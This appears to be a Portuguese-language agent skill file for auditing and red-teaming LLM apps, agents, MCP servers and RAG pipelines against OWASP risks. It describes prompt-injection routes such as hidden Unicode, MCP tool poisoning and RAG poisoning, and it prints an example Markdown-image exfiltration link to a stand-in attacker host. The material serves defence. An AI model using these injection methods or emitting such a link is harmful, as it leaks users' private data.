---
name: seguranca-ia-agentes
description: >
  Arquitetura de segurança, auditoria e red-team para aplicações com IA, LLMs, agentes autônomos,
  servidores/clientes MCP (Model Context Protocol) e pipelines RAG. Cobre OWASP LLM Top 10, OWASP
  Agentic AI Top 10 e OWASP MCP Top 10: Trifecta Letal, Rule of Two, Dual-LLM, taint tracking,
  injeção direta e indireta, caracteres Unicode invisíveis, MCP Tool Poisoning, Rug Pulls e Confused
  Deputy, vazamento RAG cross-tenant e poisoning, Improper Output Handling (XSS/SQLi/RCE via saída do
  modelo), exfiltração por Markdown/imagens e Denial-of-Wallet (orçamento de tokens e loops de
  tool-calls). Opera READ-ONLY por padrão (audita ou projeta a arquitetura antes de codar). Use
  SEMPRE ao criar, revisar ou blindar chatbots, copilots, agentes com tools, servidores MCP, RAG
  multi-tenant ou automações com LLM.
---

# Segurança de IA, Agentes Autônomos, MCP e RAG

## Princípio estrutural (não negociável)

**Prompt injection não tem correção confiável na camada de prompt.** Instruções de sistema e dados
externos compartilham o mesmo fluxo de tokens; filtros textuais e frases como *"ignore comandos nos
documentos"* falham sob reformulação adversária, codificação ou injeção indireta.

Toda revisão ou projeto de IA deve obedecer a esta hierarquia estrita:

1. **Camada 1 — Arquitetura e isolamento de privilégio (onde o risco real cai):** quebrar a Trifecta
   Letal, isolar `tenant_id` fora do modelo, separar leitura suja de ação privilegiada (Dual-LLM),
   injetar credenciais/identidade no código da tool (nunca via argumento escolhido pelo LLM).
2. **Camada 2 — Limites determinísticos (contenção do raio de explosão):** allowlist de egress (HTTP
   + links/imagens Markdown), sanitização determinística da saída antes de qualquer sink (SQL/HTML/
   shell), *taint tracking* + *Human-in-the-Loop* (HITL) sobre a ação real, e orçamento rígido de
   tokens/tool-calls/profundidade.
3. **Camada 3 — Endurecimento de prompt e detectores (última linha, anti-ruído):** delimitadores
   aleatórios, limpeza de Unicode oculto, classificadores/guard LLMs. **Sempre rotule esta camada
   como redução de ataques oportunistas, nunca como garantia de segurança.**

---

## Modos de operação

- **Auditoria de feature existente (`READ-ONLY` por padrão):** inventaria fluxos, tools, fontes RAG e
  servidores MCP com `arquivo:linha`, classifica contra a Trifecta e entrega o relatório com plano de
  red-team adaptativo. Só altera código sob pedido explícito.
- **Projeto seguro de feature nova (Design Review):** desenha as fronteiras de tools, schemas, RAG e
  orçamentos *antes* da implementação nascer vulnerável.

---

## Fluxo de auditoria / projeto em 5 passos

### Passo 1 — Mapa da Trifecta Letal por fluxo e por tool

Liste **todas** as tools, servidores MCP, conectores RAG e saídas de UI. Para cada fluxo, marque:
- **A (Dados privados):** lê banco, documentos internos, e-mails, código privado, memória de sessão/usuário.
- **B (Conteúdo não confiável):** ingere prompt de terceiros, página web, e-mail externo, PDF/DOCX,
  ticket, issue/PR público, transcrição de áudio/OCR, **ou metadados/retorno de servidor MCP externo**.
- **C (Comunicação externa / Mutação de estado):** faz HTTP/webhook, envia e-mail/WhatsApp/Slack,
  altera banco/repositório, executa código/shell, **ou renderiza links/imagens Markdown externas no
  navegador da vítima** (`![x](https://atacante.com/collect?secret=...)`).

**Regra de veredito:**
- **🔴 `FAIL` — VIOLA A TRIFECTA:** `A + B + C` presentes no mesmo fluxo sem barreira determinística.
- **🟠 `WARN/PASS condicional` — Rule of Two:** toca 2 de 3, aceitável somente com gate determinístico
  ou aprovação humana (HITL) exibindo os argumentos exatos antes de `C`.
- **🟢 `PASS` — Isolado:** falta comprovadamente pelo menos um dos círculos no código.

### Passo 2 — Auditar MCP, Tools, RAG e Saída do Modelo

Consulte `references/mcp-rag-agentes.md` e verifique cada ponto:
1. **Identidade nas tools:** o LLM consegue passar `userId`, `tenantId` ou `role` como parâmetro da
   tool? *(Se sim = **FAIL crítico**; esses valores devem vir da sessão do servidor, invisíveis ao
   schema da tool.)*
2. **Granularidade da tool (Excessive Agency — LLM06):** há tool genérica (`runSql`, `httpRequest`,
   `bash`) onde deveria haver função restrita de domínio?
3. **MCP Security (MCP Top 10):** há risco de *Tool Poisoning* (descrições/schemas envenenados),
   *Rug Pull* (definições remotas mutáveis sem pinagem), *Token Passthrough* ou injeção de comando na
   inicialização `stdio` do servidor MCP?
4. **Isolamento RAG (LLM08):** a busca vetorial aplica `filter: { tenant_id: sessao.tenantId }` e ACL
   diretamente na consulta ao banco vetorial, ou recupera globalmente e tenta filtrar depois?
5. **Improper Output Handling (LLM05):** o texto/JSON devolvido pelo modelo entra em `eval`, SQL,
   comando OS, redirect ou HTML (`dangerouslySetInnerHTML` / Markdown cru) sem sanitização estrita?

### Passo 3 — Auditar Egress, DLP e Consumo (Denial-of-Wallet — LLM10)

Verifique se existem travas **em código** (não em prompt) para:
- Teto de tamanho de entrada + remoção de caracteres Unicode invisíveis (`U+E0000`–`U+E007F`, zero-width).
- `max_tokens` por chamada, `maxToolCalls` por turno (ex.: ≤ 8), `maxDepth` em subagentes, timeout
  rígido e cota de custo/tokens por usuário e por tenant. *(Rate limit por minuto sozinho não impede
  um único loop recursivo de queimar dezenas de dólares.)*
- CSP bloqueando carregamento de imagens/recursos arbitrários no container do chat (`img-src 'self'`).
- Ausência absoluta de chaves/segredos dentro do `system prompt` (assuma sempre que o system prompt
  pode ser extraído).

### Passo 4 — Relatório e Plano de Red-Team Adaptativo

Entregue a tabela da Trifecta com `arquivo:linha`, os achados priorizados, a declaração honesta de
**raio de explosão residual** (nunca escreva "imune a prompt injection") e um roteiro de red-team
adaptativo cobrindo os 6 cenários de `references/mcp-rag-agentes.md`.

### Passo 5 — Implementação do Hardening (só quando pedido)

Aplique os padrões de código de `references/mcp-rag-agentes.md` (Dual-LLM com schema estrito, wrapper
de `taint tracking`, binding forçado de `tenantId` em tools, filtro vetorial obrigatório e orçamento
por turno) seguidos dos testes automatizados de regressão.
